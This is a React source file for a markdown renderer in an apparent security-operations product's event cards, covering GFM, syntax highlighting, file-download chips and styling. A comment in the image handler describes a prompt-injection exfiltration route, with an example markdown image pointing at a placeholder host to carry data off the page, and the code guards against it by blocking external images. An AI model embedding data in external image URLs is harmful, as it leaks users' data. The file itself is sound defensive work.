// Compact markdown renderer for long text (研判结论 / 处置建议 / 详情)
// inside event cards. GFM enabled; styled with semantic tokens so it
// follows the theme. Distinct from FloatingAi's chat renderer, which carries
// its own chat-bubble-tuned component map.

import ReactMarkdown from "react-markdown"
import remarkGfm from "remark-gfm"
import rehypeHighlight from "rehype-highlight"
import { Download } from "lucide-react"

import { cn } from "@/lib/utils"
import { cardHover } from "@/lib/styles"

// Download links minted by soc-ai's file_share tool (/api/v1/files/d/<token>,
// relative in chat, absolute in IM). Rendered as a file chip that downloads in
// place — the response is Content-Disposition: attachment, so no new tab.
const FILE_LINK = /\/api\/v1\/files\/d\/socf_[0-9a-f]{48}$/

function FileLink({ href, children }) {
  return (
    <a
      href={href}
      download
      // Small raised chip: text-xs + tight padding keeps it inside the prose
      // line box (no taller line), platform card elevation lifts it on hover.
      className={cn(
        "mx-0.5 inline-flex max-w-full items-center gap-1 rounded-md bg-muted px-1.5 py-0.5 align-middle text-xs leading-4 text-foreground no-underline",
        cardHover,
        "transition-[box-shadow,transform,background-color] hover:-translate-y-px hover:bg-card"
      )}
    >
      <Download className="size-3 shrink-0 text-primary" />
      <span className="truncate">{children}</span>
    </a>
  )
}

function isLocalImage(src) {
  if (typeof src !== "string" || !src) return false
  if (src.startsWith("data:image/") || src.startsWith("blob:")) return true
  // Root-relative only; "//host/x" is protocol-relative, i.e. another origin.
  return src.startsWith("/") && !src.startsWith("//")
}

export function MarkdownText({ children }) {
  return (
    <ReactMarkdown
      // singleTilde off: AI prose writes ranges as 14:49~14:53 / 44000~44004,
      // which GFM would otherwise render as strikethrough.
      remarkPlugins={[[remarkGfm, { singleTilde: false }]]}
      // 代码块语法高亮(只处理 pre>code;未标语言的自动识别)。配色是 index.css
      // 「对话配色」段的 --hl-* 令牌,不引 highlight.js 自带主题。
      rehypePlugins={[[rehypeHighlight, { detect: true }]]}
      components={{
        p: ({ children }) => (
          <p className="my-1 leading-relaxed first:mt-0 last:mb-0">
            {children}
          </p>
        ),
        // Assistant output is untrusted (it summarizes logs, tickets, web
        // pages), and a browser fetches an <img> on sight: `![](http://x/?q=…)`
        // would carry whatever the model was tricked into putting in the URL
        // off the page. Only same-origin and inline images render; anything
        // else becomes a plain link the operator has to click.
        img: ({ src, alt }) =>
          isLocalImage(src) ? (
            <img src={src} alt={alt || ""} className="my-1 max-w-full rounded" />
          ) : (
            <a
              href={src}
              target="_blank"
              rel="noreferrer"
              className="text-primary underline underline-offset-2"
            >
              {alt || "外部图片"}（外链，未加载）
            </a>
          ),
        a: ({ children, href }) =>
          href && FILE_LINK.test(href) ? (
            <FileLink href={href}>{children}</FileLink>
          ) : (
            <a
              href={href}
              target="_blank"
              rel="noreferrer"
              className="text-primary underline underline-offset-2"
            >
              {children}
            </a>
          ),
        // react-markdown v10 不再传 inline:行内与块级靠 CSS 区分
        // (.soc-md-code 是行内彩色小块,落在 .soc-md-pre 里时还原成块内文字)
        code: ({ node: _node, className, children, ...rest }) => (
          <code className={cn("soc-md-code", className)} {...rest}>
            {children}
          </code>
        ),
        pre: ({ children }) => <pre className="soc-md-pre">{children}</pre>,
        ul: ({ children }) => (
          <ul className="my-1 ml-4 list-disc [&>li]:mt-0.5">{children}</ul>
        ),
        ol: ({ children }) => (
          <ol className="my-1 ml-4 list-decimal [&>li]:mt-0.5">{children}</ol>
        ),
        h1: ({ children }) => (
          <h1 className="mt-2 mb-1 text-sm font-semibold first:mt-0">
            {children}
          </h1>
        ),
        h2: ({ children }) => (
          <h2 className="mt-2 mb-1 text-sm font-semibold first:mt-0">
            {children}
          </h2>
        ),
        h3: ({ children }) => (
          <h3 className="mt-1.5 mb-0.5 font-semibold first:mt-0">{children}</h3>
        ),
        blockquote: ({ children }) => (
          <blockquote className="my-1 border-l-2 border-[var(--ib-blue)] pl-2 text-muted-foreground">
            {children}
          </blockquote>
        ),
        table: ({ children }) => (
          <div className="my-1 overflow-x-auto">
            <table className="w-full">{children}</table>
          </div>
        ),
        th: ({ children }) => (
          <th className="border-b px-2 py-1 text-left font-medium">
            {children}
          </th>
        ),
        td: ({ children }) => (
          <td className="border-b border-border/50 px-2 py-1 align-top">
            {children}
          </td>
        ),
        hr: () => <hr className="my-2 border-border" />,
      }}
    >
      {children}
    </ReactMarkdown>
  )
}

export default MarkdownText
